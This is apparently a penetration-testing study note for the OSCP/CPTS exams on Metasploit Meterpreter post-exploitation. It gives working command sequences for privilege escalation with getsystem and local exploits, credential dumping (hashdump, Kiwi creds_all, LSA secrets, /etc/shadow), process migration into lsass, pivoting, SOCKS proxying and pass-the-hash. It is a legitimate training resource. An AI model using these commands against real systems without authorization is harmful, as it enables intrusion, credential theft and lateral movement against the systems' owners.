# Metasploit - Post-Exploitation (Meterpreter)

Related: [[0.8 lateral_movement]]

This file covers everything after a session opens. For pre-exploitation (setup, search, configure, payload selection), see [[metasploit]].

> **Contents** [[#Meterpreter Implementations]] · [[#First Commands After Landing]] · [[#Situational Awareness]] · [[#File System]] · [[#Process Migration]] · [[#Privilege Escalation]] · [[#Local exploit through an existing session]] · [[#Credential Harvesting]] · [[#Extensions]] · [[#Post-Exploitation Modules]] · [[#Shell Access]] · [[#Pivoting]] · [[#Session Management from Meterpreter]] · [[#Exam Tips (OSCP / CPTS)]]

> **New to Meterpreter? The one-paragraph version.** A _plain shell_ (what netcat catches) is just the target's own `cmd.exe`/`bash` piped to you — dumb: OS commands only, no tab-complete, Ctrl+C kills it. **Meterpreter is Metasploit's own agent** running in memory on the target: the same access, but with a big menu of built-in hacking commands the OS shell doesn't have — `getsystem`, `hashdump`, `upload`/`download`, `portfwd`, `migrate`, `search`. Going **plain shell → Meterpreter is an upgrade** (see `shell_to_meterpreter`). From inside Meterpreter you can also drop **down** to the raw OS shell with `shell` — and the Meterpreter commands stop working there (see [[#Shell Access]]).

---

## Meterpreter Implementations

Choose the right Meterpreter variant based on three factors: **target OS**, **available components**, and **connection type**.

|Implementation|Use When|Notes|
|---|---|---|
|`windows/x64/meterpreter`|Windows target|Most feature-rich — hashdump, getsystem, Kiwi, migrate, screenshot|
|`linux/x64/meterpreter` (Mettle)|Linux/macOS target|Core functionality — no Windows-specific commands|
|`php/meterpreter`|PHP web app exploit|No process migration, runs in web server context|
|`java/meterpreter`|Java app (Tomcat, Jenkins)|Platform-independent, smaller command set|
|`python/meterpreter`|Python available on target|Middle ground between PHP and native|

> **Match payload architecture to the target.** An x64 target (or a 64-bit process you're exploiting) needs an **`x64`** payload — `windows/x64/meterpreter/...`. A bare `windows/meterpreter/...` is the **x86** build, and a mismatch fails with e.g. `Target arch is x64, payload architecture is x86` and no session. When exploiting a specific 64-bit service (SQL Server, etc.), set the `x64` payload explicitly.

### Connection Types

|Type|Use When|
|---|---|
|`reverse_tcp`|Default — target calls back to you. Most reliable _when the target can reach you_.|
|`reverse_https`|Firewall only allows outbound HTTPS — blends with web traffic|
|`bind_tcp`|Target can't initiate outbound (or is **behind a pivot**) — you connect to it|

### Decision Examples

```
Windows target, no egress restrictions:
→ windows/x64/meterpreter/reverse_tcp

PHP web app on Linux, web traffic allowed outbound:
→ php/meterpreter/reverse_tcp

Jenkins server, only HTTPS outbound on port 443:
→ java/meterpreter/reverse_https  (set LPORT 443)

Internal host reached THROUGH a pivot session (can't call back to you):
→ windows/x64/meterpreter/bind_tcp   (see Pivoting — reverse vs bind)
```

---

## First Commands After Landing

Run these immediately after a session opens — establishes your situation before doing anything else.

```bash
sysinfo         # hostname, OS, architecture, domain
getuid          # what user you are — NT AUTHORITY\SYSTEM or a regular user?
getpid          # which process Meterpreter is running in
idletime        # how long the user has been idle at the keyboard
```

> If `getuid` shows a regular user (e.g. `STRATFORD\svc_backup`), you need privilege escalation before accessing sensitive data. If it shows `NT AUTHORITY\SYSTEM`, you have full access.

---

## Situational Awareness

```bash
# Process list — find stable processes to migrate into, spot running apps
ps

# Network interfaces — reveals internal subnets for pivoting
ifconfig

# Active connections — confirms your session, shows what target talks to
netstat

# Run a command without dropping to shell
execute -f ipconfig -i
execute -f whoami -i
```

---

## File System

```bash
pwd                                          # current directory on target
ls                                           # list files
cd C:\Users\ballen\Desktop                   # change directory
cat C:\Users\ballen\Desktop\notes.txt        # read file

# Search for files by pattern
search -f *.txt -d C:\Users                  # search in specific dir
search -f passwords.txt                      # search entire filesystem (slow)
search -f *.config                           # find config files
search -f *flag*                             # hunt flags across all drives

# Transfer files
download C:\Users\ballen\Documents\passwords.txt /home/kali/loot/
upload /home/kali/tools/winPEAS.exe C:\Temp\
```

---

## Process Migration

Moving Meterpreter from one process to another. Affects stability, privileges, and capabilities.

**Why migrate:**

- **Stability** — move out of a fragile process (browser, service) into a long-lived one (`explorer.exe`, `svchost.exe`)
- **Privilege** — inherit the privileges of the target process
- **Capability** — keystroke capture requires being in the user's desktop session (e.g. `explorer.exe`)

```bash
ps                      # list processes — find PID to migrate to
getpid                  # confirm current PID

migrate <PID>           # migrate to target process by PID
# e.g. migrate 716      (lsass.exe — needed for credential dumping)
migrate -N explorer.exe # migrate by NAME (no need to look up the PID first)

getuid                  # ALWAYS check after migrating — privileges may have changed
```

**`getuid` → `Access is denied`?** Your session sits in a process with no usable token (common after IIS/WebDAV exploits). Borrow one:

```bash
ps                      # find a process with the User column filled (e.g. NT AUTHORITY\NETWORK SERVICE)
steal_token <PID>       # take that process's token (or: migrate <PID>)
getuid                  # now works → then local_exploit_suggester
```

> **Warning:** Migration is one-way and can drop your privilege level. If you migrate from a SYSTEM process to a user process, you lose SYSTEM. Check `getuid` immediately after.

**Common migration targets:**

|Process|Why|
|---|---|
|`lsass.exe`|Runs as SYSTEM — needed for hashdump and Kiwi|
|`explorer.exe`|User's desktop session — needed for keystroke capture|
|`svchost.exe`|Long-lived, stable SYSTEM process|
|`spoolsv.exe`|Print spooler — stable SYSTEM process|

---

## Privilege Escalation

```bash
# Attempt automatic escalation to SYSTEM (named pipe impersonation, token duplication)
getsystem
getuid          # confirm — should now show NT AUTHORITY\SYSTEM

# If getsystem fails — find local privesc paths automatically
run post/multi/recon/local_exploit_suggester
```

**Common workflow if you land as a low-privilege user:**

```
getuid → not SYSTEM
→ try getsystem
→ if fails: run local_exploit_suggester → use suggested module
→ if no module works: migrate to a SYSTEM process (lsass.exe, svchost.exe)
→ getuid again to confirm
```

### Local exploit through an existing session

Local exploits (`exploit/*/local/*`, privesc) don't attack an IP. They run **through a session you already have** and open a **new** session as root/SYSTEM. Your old session stays.

```bash
# ── ATTACKER MACHINE (msfconsole) ─────────────────────────────
# 1. Park the low-priv session (or Ctrl+Z at the meterpreter prompt)
background
sessions                                   # note the Id, e.g. 1
# 2. Find the module (from local_exploit_suggester, or by name)
search baron
use exploit/linux/local/sudo_baron_samedit
# 3. Point it at the session
set SESSION 1
# 4. LHOST is NOT carried over from the first module (unless you used setg)
set LHOST tun0
show options                               # check LHOST/LPORT before running
# 5. Run → new session opens
run
# 6. Confirm
sessions                                   # new Id, e.g. 2
sessions -i 2
getuid                                     # or: shell → id
```

Reading the output:

|You see|Meaning|Do|
|---|---|---|
|`Started reverse TCP handler on <public IP>`|LHOST defaulted to the wrong interface, the shell can't come back|`set LHOST tun0`, run again|
|`incompatible session architecture: x86`|Your first session is x86 Meterpreter on an x64 box|Warning only, often still works. If not: get an x64 session first|
|`could not be validated ... may be a vulnerable build`|The check couldn't confirm|Still worth a run|
|`Exploit completed, but no session was created`|Wrong target, wrong LHOST, or patched|Fix LHOST, then `show targets` → `set target <alternative>`|
|`uid=0(root) gid=33(www-data)`|You are root (uid 0 is what counts)|Grab the flag + screenshot|

> **Port clash:** if LPORT 4444 is still in use by another handler, `set LPORT 4445`.  
> **OSCP:** the local exploit counts as Metasploit use. Fine on your one Metasploit machine (same box as the initial exploit), not on any other. Manual route for this example → [[linux]] §3.2 Case 4.

> **After `getsystem` succeeds, the whole SESSION is SYSTEM** — it swaps your session token, and every `shell` or process you spawn afterward inherits it. So if a later `whoami /priv` (in a dropped shell) suddenly shows the full ~30-privilege SYSTEM set where it showed only a handful before, that's `getsystem` having worked earlier — not magic. Confirm with `getuid` (at the meterpreter prompt) or `whoami` (in a shell) → `nt authority\system`. Caveat: service accounts (SQL Server / IIS app-pool) can carry a big privilege set _without_ being SYSTEM, so `whoami`/`getuid` is the definitive check, not the length of the privilege list.

---

## Credential Harvesting

### hashdump — Windows SAM Database

Without Meterpreter, or for LSASS / NTDS / DPAPI → [[0.7 cred_harvesting]] · use the hashes → [[netexec]] `-H`.

```bash
hashdump
# Output format: username:RID:LM_hash:NTLM_hash:::
# e.g. ballen:1001:aad3b435...:e02bc503...:::
# The NTLM hash (4th field) is what you crack or use for pass-the-hash
```

> Requires SYSTEM privileges. If you get "access denied", run `getsystem` or migrate to `lsass.exe` first.

### Kiwi (Mimikatz) — Cleartext Passwords and More

```bash
# load the extension
load kiwi               

# creds from LSASS MEMORY = only users logged in since boot
# empty on lab boxes where nobody logged in (normal!)
 # also empty if x86 meterpreter on x64 → sysinfo, then migrate to a 64-bit SYSTEM process
# on older Windows (<8.1), WDigest may return cleartext passwords
creds_all               

# SAM from the REGISTRY = hashes of ALL local accounts, logged in or not
# → works even when creds_all is empty (same data as hashdump)
lsa_dump_sam 

# LSA secrets — service account passwords, cached domain creds, DPAPI key        
lsa_dump_secrets        
```

> **Reading `lsa_dump_secrets`:** look for `cur/text:` lines. That's a **cleartext** password (e.g. `Secret : aspnet_WP_PASSWORD` → `cur/text: Q5C'181g16D'=F`). Try it for that account and reuse it elsewhere. The `cur/hex` blobs (DPAPI_SYSTEM, NL$KM) you can ignore for the exams.

> `creds_all` is the most valuable Kiwi command — on unpatched systems it retrieves cleartext passwords from WDigest memory. Always run after loading.

### Linux Credential Dumping

```bash
run post/linux/gather/hashdump      # /etc/shadow equivalent
cat /etc/passwd
cat /etc/shadow                      # needs root
```

> **What to do with harvested creds:** on a chained lab, dumped hashes/passwords are usually the key to the _next_ box — spray them (plaintext and pass-the-hash) at other hosts through your pivot. See [[windows]] (Pass the Hash) and [[pivoting]] (Credential Reuse).

---

## Extensions

```bash
# Load Kiwi (Mimikatz)
load kiwi

# Load Python interpreter — run custom scripts without uploading files
load python
python_execute "import os; print(os.environ['COMPUTERNAME'])"

# After loading any extension, check new commands
help
```

---

## Post-Exploitation Modules

Post modules run through an existing session — extend capabilities beyond built-in commands.

**Workflow:**

```bash
background                              # background current session
use post/windows/gather/enum_domain     # load post module
set SESSION 1                           # point at your session
run
```

**Useful post modules:**

```bash
# Enumeration
run post/windows/gather/enum_domain              # find domain controller
run post/windows/gather/enum_shares              # list network shares
run post/windows/gather/enum_applications        # list installed software
run post/multi/gather/env                        # dump environment variables

# Credentials
run post/windows/gather/credentials/credential_collector
run post/linux/gather/hashdump

# Privilege escalation
run post/multi/recon/local_exploit_suggester     # find local privesc paths

# Session management
run post/multi/manage/shell_to_meterpreter       # upgrade basic shell to Meterpreter

# Pivoting
run post/multi/gather/ping_sweep RHOSTS=192.168.1.0/24   # discover internal hosts
run post/multi/manage/autoroute                          # add routes through session
```

Search for more: `search type:post <keyword>`

---

## Shell Access

`shell` drops you from Meterpreter **down** into the target's native OS shell (`cmd.exe` on Windows, `/bin/sh` on Linux). Use it to run real OS commands Meterpreter has no built-in for — `net user`, `sc.exe`, `dir`, `type`, `systeminfo`.

```bash
shell           # drop into native OS shell (cmd.exe / /bin/sh)
exit            # return to Meterpreter from the shell
# or Ctrl+Z to background the shell channel (keeps it alive)
```

> **The #1 confusion — Meterpreter commands DON'T work in the dropped shell.** Once you type `shell` you're in plain cmd.exe/bash, so `getuid`, `getsystem`, `hashdump`, `load kiwi`, `migrate`, `search` all error with `'getuid' is not recognized` / `command not found`. Those are **Meterpreter** commands — they only work at the `meterpreter >` prompt. If you need one, `exit` (or Ctrl+Z) back up to Meterpreter first. Rule of thumb: **`whoami` in a shell, `getuid` in Meterpreter** — same question, two different prompts. Likewise, use `whoami /priv` / `net user` in the shell, and `getsystem` / `hashdump` up in Meterpreter.

---

## Pivoting

Once inside a host, route traffic through the session to reach internal networks. (Full treatment, including non-Metasploit tunnels: [[pivoting]].)

```bash
# From Meterpreter — add routes to the host's internal subnet(s)
run post/multi/manage/autoroute                                  # auto-detect from routing table
run post/multi/manage/autoroute -s 10.10.10.0 -n 255.255.255.0   # or specify the subnet

# From msfconsole (after backgrounding)
route add 10.10.10.0 255.255.255.0 1     # route subnet through session 1
route print                              # show current routes

# Scan the internal network through the route — MSF's OWN scanner, NOT db_nmap
# (regular nmap ignores the route; the module runs inside MSF so it obeys it)
use auxiliary/scanner/portscan/tcp
set RHOSTS 10.10.10.3
set PORTS 21,22,80,135,139,445,3389,5985
run
```

**Forward one internal port to your own localhost** (Meterpreter's equivalent of `ssh -L`):

```bash
portfwd add -l 8080 -p 80 -r 10.10.10.5     # localhost:8080 → 10.10.10.5:80
portfwd list
portfwd delete -l 8080 -p 80 -r 10.10.10.5
```

**Let your EXTERNAL tools (nmap, nxc, evil-winrm, smbclient) reach the internal net.** `autoroute` only serves _Metasploit modules_; everything else needs a SOCKS proxy layered on top of the route:

```bash
use auxiliary/server/socks_proxy
set SRVHOST 127.0.0.1
set VERSION 5
run -j                                   # -j = background job
# then add to the end of /etc/proxychains4.conf:   socks5 127.0.0.1 1080
proxychains nxc smb 10.10.10.3 -u Administrator -H <hash>
proxychains nmap -sT -Pn -p 445,3389 10.10.10.3     # -sT + -Pn through SOCKS (see 08)
proxychains evil-winrm -i 10.10.10.3 -u Administrator -H <hash>
```

> **Reverse vs bind for a PIVOTED target — the "no session was created" trap.** When you exploit an internal host reached _through_ your existing session, a `reverse_tcp` payload tells that host to call **back** to your Kali — which an internal host usually **can't route to**. The exploit fires but no session lands (`Exploit completed, but no session was created`). Use a **bind** payload instead — `windows/x64/meterpreter/bind_tcp` — so Metasploit connects _inward_ through the route to a port the target opens. **Bind = default for internal/pivoted targets; reverse = for hosts that can reach you directly.**

---

## Session Management from Meterpreter

```bash
background          # background this session (Ctrl+Z also works)
sessions            # list all sessions
sessions -i 1       # switch to (interact with) session 1
```

---

## Exam Tips (OSCP / CPTS)

- **OSCP:** everything in this note (getsystem, hashdump, kiwi, local exploits, post modules, autoroute) is Metasploit use. Only on your one Metasploit machine. Know the manual route: [[windows]], [[linux]], [[pivoting]].
- **CPTS:** no restrictions, use whatever is fastest. Still note the manual fix/root cause for the report.
- **`sysinfo` + `getuid` immediately** — first two commands after any session. Tells you what you have before you do anything else.
- **Meterpreter prompt vs dropped shell** — `getuid`/`getsystem`/`hashdump` work at `meterpreter >`; after `shell` you're in cmd.exe/bash where only OS commands work. Mixing them up is the classic time-waster (`'getuid' is not recognized`).
- **Check `getuid` after every `migrate`** — migration can silently drop your privilege level.
- **`getsystem` before `hashdump`** — hashdump needs SYSTEM. Try `getsystem` first, then `migrate` into lsass.exe if that fails. Once getsystem works, every spawned shell inherits SYSTEM.
- **`load kiwi` + `creds_all`** — often returns cleartext passwords on unpatched Windows systems. Always try it.
- **`search -f passwords.txt -d C:\Users`** — fast way to find sensitive files without manually browsing the filesystem. `search -f *flag*` for flags (`local.txt` / `proof.txt` on OSCP).
- **`local_exploit_suggester`** — fast lead list when you land as a low-privilege user. Run the suggested module through your session, and `set LHOST tun0` in every new module (see [[#Local exploit through an existing session]]).
- **`post/multi/manage/shell_to_meterpreter`** — if you get a basic shell (from a non-Metasploit exploit or netcat), upgrade it to Meterpreter with this module.
- **Match payload arch** — x64 target/process → `windows/x64/meterpreter/...`. An x86 payload against x64 fails before a session ever opens.
- **Pivoted target won't call back → use `bind_tcp`** — reverse payloads need the target to reach your Kali; internal hosts usually can't. Bind is the default for anything behind a pivot.
- **CPTS:** `autoroute` serves MSF modules; add `socks_proxy` + proxychains for external tools — nmap/nxc/evil-winrm don't obey autoroute on their own.
- **`run` inside Meterpreter** — you can run post modules directly without backgrounding: `run post/windows/gather/enum_domain SESSION=1` (or just `run post/...` and it uses the current session).